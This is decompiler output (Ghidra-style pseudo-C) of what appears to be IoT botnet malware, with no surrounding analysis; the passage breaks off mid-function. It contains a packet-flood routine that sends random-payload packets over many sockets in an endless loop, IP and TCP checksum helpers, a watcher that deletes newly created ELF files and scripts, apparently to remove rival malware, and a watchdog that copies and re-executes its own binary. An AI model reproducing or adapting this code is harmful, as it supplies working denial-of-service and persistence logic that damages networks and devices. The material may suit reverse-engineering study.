// Function: FUN_00015f08 @ 00015f08
// ---------------------------------------------------------

void FUN_00015f08(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  ushort uVar2;
  ushort uVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  ushort uVar9;
  undefined4 uVar10;
  uint uVar11;
  int iVar12;
  uint local_48;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c [2];
  
  iVar4 = FUN_0004aa7c(param_1,4);
  iVar5 = FUN_0004aa7c(param_1,4);
  if (iVar5 == 0 || iVar4 == 0) {
    FUN_0004b1e0(iVar4);
    FUN_0004b1e0(iVar5);
    return;
  }
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  local_48 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  local_48 = local_48 & 0xffff;
  uVar2 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar3 = FUN_0000b7d0(param_3,param_4,0,0x200);
  if (local_48 == 0xffff) {
    local_48 = FUN_00033818();
    local_48 = local_48 & 0xffff;
  }
  if (uVar3 < 0x579) {
    if (uVar3 == 0) {
      uVar3 = 1;
    }
  }
  else {
    uVar3 = 0x578;
  }
  if (param_1 != 0) {
    iVar8 = 0;
    do {
      *(undefined4 *)(iVar5 + iVar8 * 4) = 0xffffffff;
      iVar8 = iVar8 + 1;
    } while (iVar8 != param_1);
    iVar12 = 0;
    iVar8 = 0;
    do {
      local_2c[0] = 1;
      iVar7 = FUN_0004aa7c(uVar3,1);
      uVar9 = uVar2 >> 8 | uVar2 << 8;
      *(int *)(iVar8 + iVar4) = iVar7;
      if (iVar7 == 0) {
        return;
      }
      if (uVar2 == 0xffff) {
        uVar9 = FUN_00033818();
      }
      *(ushort *)(param_2 + 2) = uVar9;
      iVar7 = FUN_00049ebc(2,2,0);
      *(int *)(iVar8 + iVar5) = iVar7;
      if (iVar7 == -1) {
        return;
      }
      FUN_00049e74(iVar7,1,2,local_2c,4);
      iVar7 = (local_48 + iVar12) * 0x10000;
      local_38 = 0;
      local_3c = CONCAT22((ushort)((uint)iVar7 >> 8) | (ushort)(byte)((uint)iVar7 >> 0x18),2);
      iVar7 = FUN_000498e8(*(undefined4 *)(iVar8 + iVar5),&local_3c,0x10);
      iVar12 = iVar12 + 1;
      if (iVar7 != 0) {
        local_3c = local_3c & 0xffff;
        FUN_000498e8(*(undefined4 *)(iVar8 + iVar5),&local_3c,0x10);
      }
      if (*(byte *)(param_2 + 0x14) < 0x20) {
        uVar11 = *(uint *)(param_2 + 0x10);
        uVar6 = FUN_00033818();
        uVar6 = (uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 | uVar11 << 0x18
                ) + (uVar6 >> *(sbyte *)(param_2 + 0x14));
        *(uint *)(param_2 + 4) =
             uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 * 0x1000000;
      }
      FUN_00049970(*(undefined4 *)(iVar8 + iVar5),param_2,0x10);
      uVar10 = *(undefined4 *)(iVar8 + iVar5);
      uVar6 = FUN_00041168(uVar10,3,0);
      FUN_00041168(uVar10,4,uVar6 | 0x800);
      iVar8 = iVar8 + 4;
      param_2 = param_2 + 0x18;
    } while (iVar12 != param_1);
  }
  do {
    for (iVar8 = 0; iVar8 < param_1; iVar8 = iVar8 + 1) {
      uVar1 = FUN_00033818();
      uVar10 = *(undefined4 *)(iVar4 + iVar8 * 4);
      FUN_0003d000(uVar10,uVar1,uVar3);
      FUN_00049d30(*(undefined4 *)(iVar5 + iVar8 * 4),uVar10,uVar3,0x4000);
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0001621c @ 0001621c
// ---------------------------------------------------------

uint FUN_0001621c(ushort *param_1,uint param_2)

{
  ushort *puVar1;
  uint uVar2;
  
  if (param_2 < 2) {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    puVar1 = param_1;
    do {
      param_2 = param_2 - 2;
      param_1 = puVar1 + 1;
      uVar2 = uVar2 + *puVar1;
      puVar1 = param_1;
    } while (1 < param_2);
  }
  if (param_2 == 1) {
    uVar2 = uVar2 + (byte)*param_1;
  }
  uVar2 = (uVar2 & 0xffff) + (uVar2 >> 0x10);
  return ~(uVar2 + (uVar2 >> 0x10)) & 0xffff;
}

// ---------------------------------------------------------
// Function: FUN_0001626c @ 0001626c
// ---------------------------------------------------------

uint FUN_0001626c(int param_1,ushort *param_2,int param_3,int param_4)

{
  uint uVar1;
  ushort *puVar2;
  int iVar3;
  
  if (param_4 < 2) {
    iVar3 = 0;
  }
  else {
    iVar3 = 0;
    puVar2 = param_2;
    do {
      param_4 = param_4 + -2;
      param_2 = puVar2 + 1;
      iVar3 = iVar3 + (uint)*puVar2;
      puVar2 = param_2;
    } while (1 < param_4);
  }
  if (param_4 == 1) {
    iVar3 = iVar3 + (uint)(byte)*param_2;
  }
  for (uVar1 = (*(uint *)(param_1 + 0x10) & 0xffff) + (*(uint *)(param_1 + 0xc) & 0xffff) +
               (*(uint *)(param_1 + 0xc) >> 0x10) + (*(uint *)(param_1 + 0x10) >> 0x10) + param_3 +
               iVar3 + (uint)*(byte *)(param_1 + 9) * 0x100; uVar1 >> 0x10 != 0;
      uVar1 = (uVar1 & 0xffff) + (uVar1 >> 0x10)) {
  }
  return ~uVar1 & 0xffff;
}

// ---------------------------------------------------------
// Function: FUN_00016310 @ 00016310
// ---------------------------------------------------------

void FUN_00016310(undefined1 param_1)

{
  *DAT_0001631c = param_1;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00016320 @ 00016320
// ---------------------------------------------------------

void FUN_00016320(void)

{
  undefined4 *puVar1;
  
  puVar1 = DAT_0001633c;
  *DAT_00016338 = 0;
  *puVar1 = 0;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00016340 @ 00016340
// ---------------------------------------------------------

int FUN_00016340(undefined1 *param_1,int param_2)

{
  int *piVar1;
  int iVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 *puVar8;
  undefined4 local_38;
  undefined4 uStack_34;
  undefined4 uStack_30;
  undefined4 uStack_2c;
  
  piVar1 = DAT_0001641c;
  if ((param_1 != (undefined1 *)0x0) && (iVar4 = *DAT_0001641c, iVar4 != 0)) {
    if (0x2f < iVar4) {
      iVar4 = 0x30;
    }
    iVar6 = iVar4 * 0x10 + 2;
    if (iVar6 <= param_2) {
      *param_1 = 0x53;
      param_1[1] = (char)iVar4;
      piVar3 = DAT_00016424;
      iVar2 = DAT_00016420;
      if (iVar4 < 1) {
        return iVar6;
      }
      param_1 = param_1 + 2;
      iVar5 = 0;
      do {
        iVar7 = ((*piVar3 + 0x30) - *piVar1) + iVar5;
        puVar8 = (undefined4 *)
                 ((iVar7 + ((int)((longlong)DAT_00016428 * (longlong)iVar7 >> 0x23) -
                           (iVar7 >> 0x1f)) * -0x30) * 0x10 + iVar2);
        local_38 = *puVar8;
        uStack_34 = puVar8[1];
        uStack_30 = puVar8[2];
        uStack_2c = puVar8[3];
        iVar5 = iVar5 + 1;
        thunk_FUN_0003cfdc(param_1,&local_38,0x10);
        param_1 = param_1 + 0x10;
      } while (iVar5 != iVar4);
      return iVar6;
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0001642c @ 0001642c
// ---------------------------------------------------------

void FUN_0001642c(void)

{
  undefined4 uVar1;
  
  uVar1 = FUN_000420dc(0);
  *DAT_0001645c = uVar1;
  *DAT_00016460 = 0;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00016464 @ 00016464
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void FUN_00016464(uint param_1)

{
  undefined1 uVar1;
  char cVar2;
  short sVar3;
  longlong lVar4;
  int *piVar5;
  int *piVar6;
  undefined4 uVar7;
  char *pcVar8;
  undefined2 uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  char *pcVar14;
  undefined4 *puVar15;
  undefined4 local_3c;
  undefined4 local_38;
  int local_34;
  int local_30;
  undefined4 local_2c;
  int local_28 [3];
  
  iVar10 = FUN_000420dc(0);
  piVar6 = DAT_000167d4;
  piVar5 = DAT_000167cc;
  if (0xf < param_1) {
    param_1 = 0;
  }
  if (((iVar10 == *DAT_000167cc) && (*DAT_000167d0 == param_1)) && (0 < *DAT_000167d4)) {
    return;
  }
  uVar1 = *DAT_000167d8;
  *DAT_000167d0 = (byte)param_1;
  uVar7 = DAT_000167dc;
  *piVar5 = iVar10;
  local_38 = 0;
  local_3c._0_2_ = CONCAT11(uVar1,(byte)param_1);
  local_3c = (uint)(ushort)local_3c;
  local_34 = 0;
  local_30 = 0;
  iVar11 = FUN_00044828(DAT_000167e0,uVar7);
  local_28[1] = 0;
  local_28[0] = 0;
  iVar12 = FUN_0004c05c(0x1e);
  if (iVar11 != 0) {
    iVar13 = FUN_00046700(iVar11,DAT_000167e4,local_28 + 1,local_28);
    if (iVar13 != 2) {
      local_28[0] = 0;
    }
    iVar13 = iVar12 + 0x3ff;
    if (-1 < iVar12) {
      iVar13 = iVar12;
    }
    iVar13 = iVar13 >> 10;
    FUN_000444bc(iVar11);
    iVar11 = iVar13;
    if (0 < iVar13) {
      iVar11 = local_28[0];
    }
    if (0 < iVar11) {
      iVar13 = local_28[0] * iVar13;
      iVar12 = 0xffff;
      iVar11 = iVar12;
      if (iVar13 < 0x10000) {
        iVar12 = iVar13;
        iVar11 = iVar13 * 0x10000;
      }
      uVar9 = (undefined2)iVar12;
      if (iVar13 < 0x10000) {
        uVar9 = (undefined2)((uint)iVar11 >> 0x10);
      }
      goto LAB_00016540;
    }
  }
  uVar9 = 0;
LAB_00016540:
  piVar5 = DAT_000167f0;
  local_34 = *DAT_000167e8;
  sVar3 = *DAT_000167ec;
  local_3c = CONCAT22(uVar9,(ushort)local_3c);
  local_38 = CONCAT22(local_38._2_2_,sVar3);
  if ((local_34 < 1) || (iVar10 <= local_34)) {
    local_34 = 0;
  }
  else {
    local_34 = iVar10 - local_34;
  }
  if (sVar3 != -1) {
    *DAT_000167ec = sVar3 + 1;
  }
  iVar11 = DAT_000167f8;
  iVar12 = *piVar5 + 1;
  lVar4 = (longlong)DAT_000167f4;
  iVar13 = *piVar6;
  puVar15 = (undefined4 *)(*piVar5 * 0x10 + DAT_000167f8);
  *puVar15 = local_3c;
  puVar15[1] = local_38;
  puVar15[2] = local_34;
  puVar15[3] = iVar10;
  *piVar5 = iVar12 + ((int)(lVar4 * iVar12 >> 0x23) - (iVar12 >> 0x1f)) * -0x30;
  pcVar8 = DAT_000167fc;
  if (iVar13 < 0x30) {
    *DAT_000167d4 = iVar13 + 1;
  }
  cVar2 = *pcVar8;
  *DAT_00016800 = 0;
  local_30 = iVar10;
  if (cVar2 == '\0') {
    pcVar14 = (char *)FUN_0002ef5c();
    if ((pcVar14 != (char *)0x0) && (*pcVar14 != '\0')) {
      FUN_00044878(pcVar8,0x140,DAT_00016808,pcVar14);
    }
    if (*pcVar8 == '\0') {
      return;
    }
  }
  iVar10 = FUN_0004cec0(DAT_000167fc,0x441,0x180);
  if (-1 < iVar10) {
    iVar12 = FUN_000417c4(iVar10,0,2);
    if (iVar12 < 0x2001) {
      if (iVar12 == 0) {
        local_2c = DAT_00016804;
        iVar11 = FUN_0004cf50(iVar10,&local_2c,4);
        if (iVar11 != 4) {
          FUN_0004ce30(iVar10);
          return;
        }
      }
      FUN_0004cf50(iVar10,&local_3c,0x10);
      FUN_0004ce30(iVar10);
    }
    else {
      local_2c = DAT_00016804;
      FUN_0004ce30(iVar10);
      iVar10 = FUN_0004cec0(DAT_000167fc,0x241,0x180);
      if (-1 < iVar10) {
        iVar12 = FUN_0004cf50(iVar10,&local_2c,4);
        if ((iVar12 == 4) && (iVar12 = *piVar6, 0 < iVar12)) {
          iVar13 = 0;
          do {
            iVar12 = (*piVar5 + 0x30 + iVar13) - iVar12;
            iVar12 = FUN_0004cf50(iVar10,(iVar12 + ((int)((longlong)DAT_000167f4 * (longlong)iVar12
                                                         >> 0x23) - (iVar12 >> 0x1f)) * -0x30) *
                                         0x10 + iVar11,0x10);
            iVar13 = iVar13 + 1;
            if (iVar12 != 0x10) break;
            iVar12 = *piVar6;
          } while (iVar13 < iVar12);
        }
        FUN_0004ce30(iVar10);
      }
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001680c @ 0001680c
// ---------------------------------------------------------

void FUN_0001680c(void)

{
  longlong lVar1;
  char *pcVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  char *pcVar7;
  uint uVar8;
  int iVar9;
  int *piVar10;
  int iVar11;
  int iVar12;
  undefined4 *puVar13;
  undefined4 local_3c;
  undefined4 uStack_38;
  undefined4 uStack_34;
  int *piStack_30;
  int local_2c [2];
  
  pcVar2 = DAT_000169a0;
  local_2c[0] = 0;
  if (*DAT_000169a0 == '\0') {
    pcVar7 = (char *)FUN_0002ef5c();
    if ((pcVar7 != (char *)0x0) && (*pcVar7 != '\0')) {
      FUN_00044878(pcVar2,0x140,DAT_000169b8,pcVar7);
    }
    if (*pcVar2 == '\0') {
      return;
    }
  }
  iVar4 = FUN_0004cec0(DAT_000169a0,0);
  if (-1 < iVar4) {
    iVar5 = FUN_0004cfe0(iVar4,local_2c,4);
    if ((iVar5 == 4) && (local_2c[0] == DAT_000169a4)) {
      iVar5 = FUN_000417c4(iVar4,0,2);
      iVar9 = iVar5 + -4;
      if (iVar9 < 0) {
        iVar9 = iVar5 + 0xb;
      }
      uVar8 = (iVar9 >> 4) - 0x30;
      uVar8 = uVar8 & ~((int)uVar8 >> 0x1f);
      iVar5 = FUN_000417c4(iVar4,uVar8 * 0x10 + 4,0);
      piVar10 = DAT_000169ac;
      piVar3 = DAT_000169a8;
      if (-1 < iVar5) {
        iVar5 = (iVar9 >> 4) - uVar8;
        *DAT_000169a8 = 0;
        *piVar10 = 0;
        if (0 < iVar5) {
          iVar9 = 0;
          do {
            iVar6 = FUN_0004cfe0(iVar4,&local_3c,0x10);
            iVar9 = iVar9 + 1;
            if (iVar6 != 0x10) break;
            iVar12 = *piVar3;
            iVar6 = iVar12 + 1;
            lVar1 = (longlong)DAT_000169b0;
            iVar11 = *DAT_000169ac;
            puVar13 = (undefined4 *)(iVar12 * 0x10 + DAT_000169b4);
            *puVar13 = local_3c;
            puVar13[1] = uStack_38;
            puVar13[2] = uStack_34;
            puVar13[3] = piStack_30;
            piVar10 = piStack_30;
            if (iVar11 < 0x30) {
              piVar10 = DAT_000169ac;
            }
            if (iVar11 < 0x30) {
              *piVar10 = iVar11 + 1;
            }
            *piVar3 = iVar6 + ((int)(lVar1 * iVar6 >> 0x23) - (iVar6 >> 0x1f)) * -0x30;
          } while (iVar9 != iVar5);
        }
      }
    }
    FUN_0004ce30(iVar4);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000169bc @ 000169bc
// ---------------------------------------------------------

bool FUN_000169bc(undefined4 param_1)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  undefined1 auStack_70 [16];
  uint local_60;
  char local_12;
  char local_11;
  
  uVar1 = FUN_00047ca0(DAT_00016b4c);
  iVar2 = FUN_00048014(param_1,DAT_00016b4c,uVar1);
  if (iVar2 != 0) {
    uVar1 = FUN_00047ca0(DAT_00016b50);
    iVar2 = FUN_00048014(param_1,DAT_00016b50,uVar1);
    if (iVar2 != 0) {
      uVar1 = FUN_00047ca0(DAT_00016b54);
      iVar2 = FUN_00048014(param_1,DAT_00016b54,uVar1);
      if (iVar2 != 0) {
        uVar1 = FUN_00047ca0(DAT_00016b58);
        iVar2 = FUN_00048014(param_1,DAT_00016b58,uVar1);
        if (iVar2 != 0) {
          uVar1 = FUN_00047ca0(DAT_00016b5c);
          iVar2 = FUN_00048014(param_1,DAT_00016b5c,uVar1);
          if (iVar2 != 0) {
            uVar1 = FUN_00047ca0(DAT_00016b60);
            iVar2 = FUN_00048014(param_1,DAT_00016b60,uVar1);
            if (iVar2 != 0) {
              uVar1 = FUN_00047ca0(DAT_00016b64);
              iVar2 = FUN_00048014(param_1,DAT_00016b64,uVar1);
              if (iVar2 != 0) {
                iVar2 = FUN_00041ff8(param_1,auStack_70);
                if (iVar2 == 0) {
                  if ((local_60 & 0x49) != 0) {
                    return true;
                  }
                  iVar2 = FUN_0004cec0(param_1);
                  if (-1 < iVar2) {
                    iVar3 = FUN_0004cfe0(iVar2,&local_12,2);
                    FUN_0004ce30(iVar2);
                    if (iVar3 == 2) {
                      if (local_12 == '\x7f') {
                        return local_11 == 'E';
                      }
                      if (local_12 == '#') {
                        return local_11 == '!';
                      }
                    }
                  }
                }
                return false;
              }
            }
          }
        }
      }
    }
  }
  return true;
}

// ---------------------------------------------------------
// Function: FUN_00016b68 @ 00016b68
// ---------------------------------------------------------

void FUN_00016b68(void)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  int local_1230 [4];
  undefined1 auStack_1220 [4080];
  undefined1 auStack_230 [256];
  int local_130 [32];
  int local_b0 [32];
  int local_30;
  int local_2c;
  
  iVar4 = FUN_0004166c();
  piVar2 = DAT_0001704c;
  *DAT_0001704c = iVar4;
  iVar6 = DAT_00017050;
  if (iVar4 < 0) {
    return;
  }
  iVar5 = FUN_000415e8(iVar4,DAT_00017050,0x18a);
  iVar4 = DAT_00017054;
  if (iVar5 != -1) {
    local_130[0] = iVar6;
    local_b0[0] = iVar5;
  }
  uVar8 = (uint)(iVar5 != -1);
  iVar5 = FUN_000415e8(*piVar2,DAT_00017054,0x18a);
  iVar6 = DAT_00017058;
  piVar1 = DAT_0001704c;
  if (iVar5 != -1) {
    uVar9 = uVar8 + 1;
    local_130[uVar8] = iVar4;
    local_b0[uVar8] = iVar5;
    uVar8 = uVar9;
    if (uVar9 == 0x20) goto LAB_00016e10;
  }
  iVar5 = FUN_000415e8(*DAT_0001704c,DAT_00017058,0x18a);
  iVar4 = DAT_0001705c;
  if (iVar5 != -1) {
    uVar9 = uVar8 + 1;
    local_130[uVar8] = iVar6;
    local_b0[uVar8] = iVar5;
    uVar8 = uVar9;
    if (uVar9 == 0x20) goto LAB_00016e10;
  }
  iVar5 = FUN_000415e8(*piVar1,DAT_0001705c,0x18a);
  iVar6 = DAT_00017060;
  if (iVar5 != -1) {
    uVar9 = uVar8 + 1;
    local_130[uVar8] = iVar4;
    local_b0[uVar8] = iVar5;
    uVar8 = uVar9;
    if (uVar9 == 0x20) goto LAB_00016e10;
  }
  iVar5 = FUN_000415e8(*piVar1,DAT_00017060,0x18a);
  iVar4 = DAT_00017064;
  if (iVar5 != -1) {
    uVar9 = uVar8 + 1;
    local_130[uVar8] = iVar6;
    local_b0[uVar8] = iVar5;
    uVar8 = uVar9;
    if (uVar9 == 0x20) goto LAB_00016e10;
  }
  iVar5 = FUN_000415e8(*piVar1,DAT_00017064,0x18a);
  iVar6 = DAT_00017068;
  if (iVar5 != -1) {
    uVar9 = uVar8 + 1;
    local_130[uVar8] = iVar4;
    local_b0[uVar8] = iVar5;
    uVar8 = uVar9;
    if (uVar9 == 0x20) goto LAB_00016e10;
  }
  iVar5 = FUN_000415e8(*piVar1,DAT_00017068,0x18a);
  iVar4 = DAT_0001706c;
  if (iVar5 != -1) {
    uVar9 = uVar8 + 1;
    local_130[uVar8] = iVar6;
    local_b0[uVar8] = iVar5;
    uVar8 = uVar9;
    if (uVar9 == 0x20) goto LAB_00016e10;
  }
  iVar5 = FUN_000415e8(*piVar1,DAT_0001706c,0x18a);
  iVar6 = DAT_00017070;
  if (iVar5 != -1) {
    uVar9 = uVar8 + 1;
    local_130[uVar8] = iVar4;
    local_b0[uVar8] = iVar5;
    uVar8 = uVar9;
    if (uVar9 == 0x20) goto LAB_00016e10;
  }
  iVar5 = FUN_000415e8(*piVar1,DAT_00017070,0x18a);
  iVar4 = DAT_00017074;
  uVar9 = uVar8;
  if (iVar5 != -1) {
    uVar9 = uVar8 + 1;
    local_130[uVar8] = iVar6;
    local_b0[uVar8] = iVar5;
    if (uVar9 == 0x20) goto LAB_00016e10;
  }
  iVar6 = FUN_000415e8(*piVar1,DAT_00017074,0x18a);
  if (iVar6 != -1) {
    local_130[uVar9] = iVar4;
    local_b0[uVar9] = iVar6;
    uVar9 = uVar9 + 1;
  }
LAB_00016e10:
LAB_00016e20:
  iVar6 = FUN_0004cfe0(*piVar2,local_1230,0x1000);
  piVar1 = DAT_0001704c;
  do {
    DAT_0001704c = piVar1;
    if (iVar6 < 1) {
      FUN_0004ce30(*piVar1);
      *piVar1 = -1;
      return;
    }
    iVar4 = 0;
    do {
      uVar8 = *(uint *)((int)local_1230 + iVar4 + 4);
      if ((uVar8 & 0x4000) == 0) {
        iVar5 = *(int *)((int)local_1230 + iVar4 + 0xc);
        if (((iVar5 != 0) && ((uVar8 & 0x40000000) == 0)) && (uVar9 != 0)) {
          iVar7 = *(int *)((int)local_1230 + iVar4);
          if (iVar7 == local_b0[0]) {
            uVar8 = 0;
          }
          else {
            uVar8 = 0;
            do {
              uVar8 = uVar8 + 1;
              if (uVar8 == uVar9) goto LAB_00016ea4;
            } while (local_b0[uVar8] != iVar7);
          }
          if (local_130[uVar8] != 0) {
            iVar5 = FUN_00044878(auStack_230,0x100,DAT_00017080,local_130[uVar8],
                                 auStack_1220 + iVar4);
            if ((((0xff < iVar5) ||
                 ((iVar5 = FUN_0002ef5c(), iVar5 != 0 &&
                  (iVar5 = FUN_00048388(auStack_230,iVar5), iVar5 != 0)))) ||
                (iVar5 = FUN_00033bb8(auStack_230), iVar5 != 0)) ||
               (iVar5 = FUN_000169bc(auStack_230), iVar5 == 0)) goto LAB_00016fcc;
            FUN_00042194(auStack_230);
            iVar5 = *(int *)((int)local_1230 + iVar4 + 0xc);
          }
        }
LAB_00016ea4:
        iVar4 = iVar4 + 0x10 + iVar5;
      }
      else {
LAB_00016fcc:
        iVar4 = *(int *)((int)local_1230 + iVar4 + 0xc) + 0x10 + iVar4;
      }
    } while (iVar4 < iVar6);
    FUN_0004c680(100000);
    iVar6 = FUN_000420dc(0);
    piVar1 = DAT_00017078;
    if (*DAT_00017078 == 0) {
      iVar4 = FUN_00041504();
      *piVar1 = iVar4;
    }
    iVar4 = FUN_00041504();
    piVar3 = DAT_0001707c;
    if (((iVar4 == *piVar1) || (iVar6 - *DAT_0001707c < 0x1e)) ||
       ((iVar4 = FUN_0002ef5c(), iVar4 == 0 || (iVar5 = FUN_000412c4(iVar4,1), iVar5 != 0))))
    goto LAB_00016e20;
    local_2c = FUN_0004c740();
    if (local_2c == 0) {
      local_30 = iVar4;
      thunk_FUN_0004b758(DAT_00017088,DAT_00017084,1);
      FUN_0004bedc(iVar4,&local_30);
                    /* WARNING: Subroutine does not return */
      FUN_0004125c(1);
    }
    *piVar3 = iVar6;
    iVar6 = FUN_0004cfe0(*piVar2,local_1230,0x1000);
    piVar1 = DAT_0001704c;
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0001708c @ 0001708c
// ---------------------------------------------------------

void FUN_0001708c(void)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  int *piVar8;
  int iVar9;
  undefined4 uVar10;
  int iVar11;
  undefined1 auStack_1598 [4096];
  undefined1 auStack_598 [600];
  undefined1 auStack_340 [512];
  undefined1 auStack_140 [256];
  char *local_40;
  int local_3c;
  undefined1 *local_38;
  int local_34;
  uint local_30;
  uint local_2c [2];
  
  iVar2 = FUN_000420dc(0);
  piVar1 = DAT_00017650;
  if (iVar2 - *DAT_0001764c < 3) {
LAB_00017234:
    if (iVar2 - *DAT_0001766c < 0x1e) {
      return;
    }
    *DAT_0001766c = iVar2;
    FUN_00035090();
    FUN_0000a8bc();
    FUN_000341b0();
    iVar3 = FUN_000420dc(0);
    if (iVar3 - *DAT_00017670 < 300) goto LAB_00017284;
    *DAT_00017670 = iVar3;
    pcVar4 = (char *)FUN_0002ef5c();
    if (((pcVar4 == (char *)0x0) || (*pcVar4 == '\0')) ||
       (iVar3 = FUN_000334c4(DAT_00017654,local_2c), iVar3 != 0)) goto LAB_00017284;
    iVar3 = FUN_000334c4(pcVar4,&local_30);
    if (iVar3 == 0) {
      if (local_2c[0] != local_30) {
        FUN_000341b0();
        local_40 = pcVar4;
        local_3c = iVar3;
        thunk_FUN_0004b758(DAT_00017688,DAT_00017684,1);
        FUN_0004bedc(pcVar4,&local_40);
      }
      goto LAB_00017284;
    }
  }
  else {
    iVar3 = *DAT_00017650;
    *DAT_0001764c = iVar2;
    if (iVar3 != -1) {
      iVar3 = FUN_0004178c(iVar3,0);
      if ((iVar3 != 0) && (piVar8 = (int *)FUN_00042ab8(), *piVar8 == 3)) {
        *piVar1 = -1;
        goto LAB_000170e8;
      }
      if (*piVar1 == -1) goto LAB_000170e8;
LAB_000170fc:
      FUN_0001b370();
      iVar3 = FUN_0003d5ec();
      if (iVar3 == 0) {
        FUN_0003d6f4();
      }
      iVar3 = FUN_0002d6e8();
      if (iVar3 == 0) {
        FUN_0002e968();
      }
      iVar3 = FUN_00041cbc(DAT_00017654,auStack_340,0x1ff);
      if (0 < iVar3) {
        auStack_340[iVar3] = 0;
        iVar3 = FUN_00048388(auStack_340,DAT_00017658);
        if (((iVar3 != 0) && (pcVar4 = (char *)FUN_0002ef5c(), pcVar4 != (char *)0x0)) &&
           (*pcVar4 != '\0')) {
          FUN_00044878(auStack_598,600,DAT_0001765c,pcVar4);
          iVar3 = FUN_000412c4(pcVar4,4);
          if ((iVar3 == 0) && (iVar3 = FUN_0004cec0(pcVar4), -1 < iVar3)) {
            iVar11 = FUN_0004cec0(auStack_598,0x241,0x1ed);
            if (iVar11 < 0) {
              FUN_0004ce30(iVar3);
            }
            else {
              do {
                iVar5 = FUN_0004cfe0(iVar3,auStack_1598,0x1000);
                if (iVar5 < 1) {
                  FUN_0004ce30(iVar3);
                  FUN_0004ce30(iVar11);
                  if (iVar5 == 0) {
                    FUN_0004133c(auStack_598,0x1ed);
                    local_38 = auStack_598;
                    local_34 = iVar5;
                    thunk_FUN_0004b758(DAT_00017688,DAT_00017684,1);
                    FUN_0004bedc(auStack_598,&local_38);
                  }
                  else {
                    FUN_00042194(auStack_598);
                  }
                  goto LAB_000171ac;
                }
                iVar6 = FUN_0004cf50(iVar11,auStack_1598,iVar5);
              } while (iVar5 == iVar6);
              FUN_0004ce30(iVar3);
              FUN_0004ce30(iVar11);
              FUN_00042194(auStack_598);
            }
          }
        }
      }
LAB_000171ac:
      iVar3 = FUN_000420dc(0);
      uVar10 = DAT_00017680;
      if (0x3b < iVar3 - *DAT_00017660) {
        *DAT_00017660 = iVar3;
        iVar3 = FUN_0004cec0(uVar10,0);
        if (-1 < iVar3) {
          iVar11 = FUN_0004cfe0(iVar3,auStack_140,0xff);
          FUN_0004ce30(iVar3);
          if (0 < iVar11) {
            auStack_140[iVar11] = 0;
            iVar3 = FUN_00047df0(auStack_140,0x2f);
            if (iVar3 != 0) {
              FUN_0003a578();
            }
          }
        }
      }
      piVar1 = DAT_00017664;
      if (*DAT_00017664 < 0) {
        iVar3 = FUN_000420dc(0);
        uVar10 = DAT_00017690;
        if ((*DAT_0001768c == 0) || (0x3b < iVar3 - *DAT_0001768c)) {
          *DAT_0001768c = iVar3;
          iVar3 = FUN_0004cec0(uVar10,0x801);
          *piVar1 = iVar3;
          if (-1 < iVar3) goto LAB_000171dc;
        }
      }
      else {
LAB_000171dc:
        local_2c[0] = local_2c[0] & 0xffffff00;
        FUN_0004cf50(*piVar1,local_2c,1);
      }
      piVar1 = DAT_00017668;
      if (((0 < *DAT_00017668) && (iVar3 = FUN_0004178c(*DAT_00017668,0), iVar3 != 0)) &&
         (piVar8 = (int *)FUN_00042ab8(), *piVar8 == 3)) {
        *piVar1 = 0;
        FUN_00021150();
      }
      iVar3 = FUN_00025098();
      if (iVar3 == 0) {
        FUN_0002888c();
      }
      iVar3 = FUN_0002f410();
      if (iVar3 == 0) {
        FUN_0002ef78();
      }
      goto LAB_00017234;
    }
LAB_000170e8:
    iVar3 = FUN_0004c740();
    *piVar1 = iVar3;
    if (iVar3 != 0) goto LAB_000170fc;
    FUN_000419dc(1,1);
    FUN_0003a578();
    FUN_00016b68();
    FUN_0004bd6c(0);
  }
  FUN_000341b0();
LAB_00017284:
  iVar3 = DAT_00017674;
  iVar11 = 0;
  do {
    uVar10 = *(undefined4 *)(iVar11 + iVar3);
    iVar5 = FUN_0004269c(uVar10);
    if (iVar5 != 0) {
      iVar6 = FUN_0002ef5c();
      iVar9 = 0;
LAB_000172ac:
      iVar7 = FUN_00042810(iVar5);
      if (iVar7 != 0) {
        while (*(char *)(iVar7 + 0xb) != '.') {
          iVar9 = iVar9 + 1;
          if (0x1000 < iVar9) goto LAB_00017354;
          iVar7 = FUN_00044878(auStack_340,0x200,DAT_00017678,uVar10,iVar7 + 0xb);
          if ((((0x1ff < iVar7) ||
               ((iVar6 != 0 && (iVar7 = FUN_00048388(auStack_340,iVar6), iVar7 != 0)))) ||
              (iVar7 = FUN_00033bb8(auStack_340), iVar7 != 0)) ||
             (iVar7 = FUN_000169bc(auStack_340), iVar7 == 0)) break;
          FUN_00042194(auStack_340);
          iVar7 = FUN_00042810(iVar5);
          if (iVar7 == 0) goto LAB_00017354;
        }
        goto LAB_000172ac;
      }
LAB_00017354:
      FUN_000424bc(iVar5);
    }
    iVar11 = iVar11 + 4;
    if (iVar11 == 0x1c) {
      if (299 < iVar2 - *DAT_0001767c) {
        *DAT_0001767c = iVar2;
